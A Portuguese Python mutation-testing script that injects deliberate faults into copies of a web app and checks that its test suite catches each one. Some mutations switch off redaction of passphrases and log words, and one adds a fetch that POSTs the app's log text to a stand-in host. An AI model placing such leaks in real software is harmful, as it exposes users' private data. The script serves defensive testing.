# Erros de propósito da caixa negra (tarefa E): cada um numa cópia da pasta web-beta; caixa.test.js tem de falhar.
# Uso, na raiz do repositório: python3 docs/relatorios/e-erros-de-proposito.py
import subprocess, tempfile, shutil, os, sys, concurrent.futures as cf
M = [
 ('o texto ditado volta ao registo do microfone', 'extras.js', "tx('{n} palavras', { n: cvWords(got).length })", "'texto: ' + got"),
 ('as palavras dos registos deixam de ser tiradas', 'caixa.js', "const W = cxPrivate(); if (W.size)", "const W = new Set(); if (W.size)"),
 ('os campos do ecrã (frases-passe) deixam de ser tirados', 'caixa.js', "add(e.value); }", "add(''); }"),
 ('as aspas deixam de ser tiradas', 'caixa.js', "s = s.replace(/\"[^\"]*\"|“", "s = s.replace(/““\"[^\"]*\"|“"),
 ('os textos de cx() deixam de ser limpos', 'caixa.js', ": cxTxt(v, true); }", ": String(v); }"),
 ('o anel fica com 50 em vez de 500', 'caixa.js', "const CX_MAX = 500", "const CX_MAX = 50"),
 ('os repetidos ocupam uma linha cada', 'caixa.js', "x.t - y.t < 36e5", "x.t - y.t < 0"),
 ('sem travão nas avalanches', 'caixa.js', "++cxBurst[1] > 40", "++cxBurst[1] > 4000"),
 ('as promessas rejeitadas deixam de ser ouvidas', 'caixa.js', "addEventListener('unhandledrejection'", "addEventListener('unhandled'"),
 ('a falha do plugin não chega a quem chamou', 'caixa.js', "p.then(null, e => cxE(", "p = p.then(null, e => cxE("),
 ('a falta de rede na sincronização não fica registada', 'cloud.js', "catch (e) { cxE('SYNC-001', e, { f: fn }); throw e; }", "catch (e) { throw e; }"),
 ('os registos que não se abrem passam em silêncio', 'cloud.js', "catch (e) { bad++; continue; }", "catch (e) { continue; }"),
 ('armazenamento cheio: a caixa não dá o lugar aos registos', 'app.js', "cxFree(); try { return localStorage.setItem(LS.pre + k", "try { return localStorage.setItem(LS.pre + k"),
 ('uma falha da cópia prende as seguintes', 'backup.js', "catch (e) { cxE('COP-003', e); bkSet({ err: 'fail', errAt: Date.now() }); return { ok: false, err: 'fail' }; } finally { bkBusy = false; }", "catch (e) { return { ok: false, err: 'fail' }; }"),
 ('o service worker deixa de avisar', 'sw.js', "await note('SW-002', x); throw x;", "throw x;"),
 ('Copiar envia também para fora', 'extras.js', "async cxcopy() { try {", "async cxcopy() { fetch('https://exemplo.invalid/', { method: 'POST', body: cxText('') }).catch(() => { }); try {"),
 ('um código muda de texto só no código', 'caixa.js', "'Microfone sem autorização'", "'Microfone proibido'"),
 ('um texto fica por traduzir', 'lang.js', '["Só falhas",', '["So falhas",'),
]
def run(a):
    i, (n, f, x, y) = a
    with tempfile.TemporaryDirectory() as d:
        w = d + '/web'; shutil.copytree('web-beta', w); s = open(f'{w}/{f}').read()
        if x not in s: return n, 'NÃO APLICADO', ''
        open(f'{w}/{f}', 'w').write(s.replace(x, y, 1))
        r = subprocess.run(['node', 'tests/assistente/caixa.test.js', w], capture_output=True, text=True, timeout=400, env={**os.environ, 'PORTA': str(8900 + i)})
        bad = [l.strip() for l in r.stdout.split('\n') if '✗' in l or 'ERRO' in l]
        return n, 'apanhado' if r.returncode else 'PASSOU SEM SER APANHADO', (bad or [''])[0][:170]
with cf.ThreadPoolExecutor(int(os.environ.get('TRABALHOS', 3))) as ex:
    R = []
    for r in ex.map(run, enumerate(M)): R.append(r); print(' · '.join(r), flush=True)
print(f"\n{sum(r[1] == 'apanhado' for r in R)} de {len(R)} apanhados"); sys.exit(any(r[1] != 'apanhado' for r in R))
